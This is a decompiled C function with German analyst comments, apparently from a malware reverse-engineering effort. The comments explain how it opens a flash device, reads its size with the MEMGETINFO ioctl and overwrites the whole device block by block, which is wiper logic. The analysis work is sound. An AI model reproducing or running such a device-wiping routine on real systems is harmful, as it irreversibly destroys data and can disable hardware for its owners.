/*
Die Funktion stellt einen Handle zu einer Datei her, Ruft den IOCTL Call MEMGETINFO aus um die Größe des Blocks zu Erhalten
Anschließend Spring das Programm mit LSeek zurück an den Anfang und überschreibt das Gerät mit 0x400 Byte großen Blöcken
 
*/
void FUN_GeraetOeffnenGroesseUeberpruefenWriteSyncSchliessen(void)

{
  bool bVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  uint uVar5;
  uint local_28;
  uint local_24;
  
  iVar2 = FUN_SyscallOpenWrapper();
  if (-1 < iVar2) {
    local_24 = 0;
    local_28 = 0;
    iVar2 = FUN_Syscallsys_ioctlWrapper(); //MEMGETINFO, Größe des Blocks
    if (iVar2 != 0) { //Errorwerte setzten falls MEMGETINFO fehlschlägt
      local_24 = 0xffffffff;
      local_28 = 0xffffffff;
    }
    uVar3 = FUN_SyscallLseekWrapper(); //Setzen von Schreibepointer
    iVar2 = 0;
    uVar5 = (int)uVar3 >> 0x1f;
    while ((uVar5 < local_28 || ((local_28 == uVar5 && (uVar3 < local_24))))) {
      iVar4 = FUN_SycallWriteWrapper(); //Schreibbefehl, blockweise Überschreiben
      bVar1 = 0x400 < iVar2; //Verifizieren ob Counter > 1024 wird
      iVar2 = iVar2 + 1;
      if (iVar4 < 1) break;
      if (bVar1) { //Nach 1024 durchläufen Wahr
        iVar2 = 0;
        FUN_SyscallfSyncWrapper(); //Synschronisation von Änderungen zum Speicher
      }
      uVar5 = (uVar3 + 0x40000 < uVar3) + uVar5;
      uVar3 = uVar3 + 0x40000;
    }
    FUN_SyscallfSyncWrapper(); //Synschronisation von Änderungen zum Speicher
    FUN_CloseSyscallWrapper(); //Handle schließen
  }
  return;
}

